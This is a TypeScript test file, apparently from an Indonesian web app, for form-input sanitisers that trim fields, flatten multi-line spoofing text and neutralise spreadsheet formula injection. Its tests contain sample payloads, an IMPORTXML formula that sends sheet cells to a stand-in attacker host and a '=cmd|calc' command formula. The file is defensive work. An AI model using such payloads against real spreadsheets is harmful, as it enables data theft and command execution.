import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import {
  DEFAULT_MAX_LENGTH,
  oneLine,
  readField,
  sheetSafe,
  sheetSafePayload,
} from '../app/lib/formInput.ts';

describe('readField', () => {
  it('memangkas spasi di ujung', () => {
    assert.equal(readField('  Budi Santoso  '), 'Budi Santoso');
  });

  it('membatasi panjang isian', () => {
    const panjang = 'a'.repeat(5000);
    assert.equal(readField(panjang).length, DEFAULT_MAX_LENGTH);
    assert.equal(readField(panjang, 10).length, 10);
  });

  it('mengembalikan string kosong untuk apa pun yang bukan teks', () => {
    for (const nilai of [undefined, null, 42, {}, [], true]) {
      assert.equal(readField(nilai), '');
    }
  });
});

describe('sheetSafe', () => {
  it('menetralkan setiap karakter pembuka rumus', () => {
    for (const awalan of ['=', '+', '-', '@']) {
      const jahat = `${awalan}IMPORTXML("https://penyerang/?d="&JOIN(",",A1:Z200))`;
      assert.equal(sheetSafe(jahat), `'${jahat}`);
    }
  });

  it('membiarkan nilai biasa apa adanya', () => {
    for (const nilai of ['Budi Santoso', 'toko@contoh.com', '628123456789', 'Rp10-50 juta']) {
      assert.equal(sheetSafe(nilai), nilai);
    }
  });

  it('menjaga nomor telepon yang sah tetap utuh, cuma tidak dieksekusi', () => {
    // Kalau karakternya dibuang alih-alih dikutip, nomor ini rusak jadi "62812...".
    assert.equal(sheetSafe('+628123456789'), "'+628123456789");
  });

  it('tidak tersandung string kosong', () => {
    assert.equal(sheetSafe(''), '');
  });
});

describe('sheetSafePayload', () => {
  it('membersihkan seluruh nilai teks dan membiarkan tipe lain', () => {
    const hasil = sheetSafePayload({
      nama: '=cmd|calc',
      jumlah: 3,
      catatan: 'biasa saja',
      kosong: null,
    });
    assert.deepEqual(hasil, {
      nama: "'=cmd|calc",
      jumlah: 3,
      catatan: 'biasa saja',
      kosong: null,
    });
  });
});

describe('oneLine', () => {
  it('meruntuhkan blok palsu jadi satu baris', () => {
    const palsu = 'Budi\n\n*Lead Baru dari Website SDBI*\nNama: Penipu\nWhatsApp: 628999';
    const hasil = oneLine(palsu);
    assert.doesNotMatch(hasil, /\n/);
    assert.equal(hasil, 'Budi *Lead Baru dari Website SDBI* Nama: Penipu WhatsApp: 628999');
  });

  it('ikut menangani carriage return dan tab', () => {
    assert.equal(oneLine('a\r\nb\tc'), 'a b c');
  });

  it('membiarkan teks satu baris apa adanya', () => {
    assert.equal(oneLine('Toko Maju Jaya'), 'Toko Maju Jaya');
  });
});
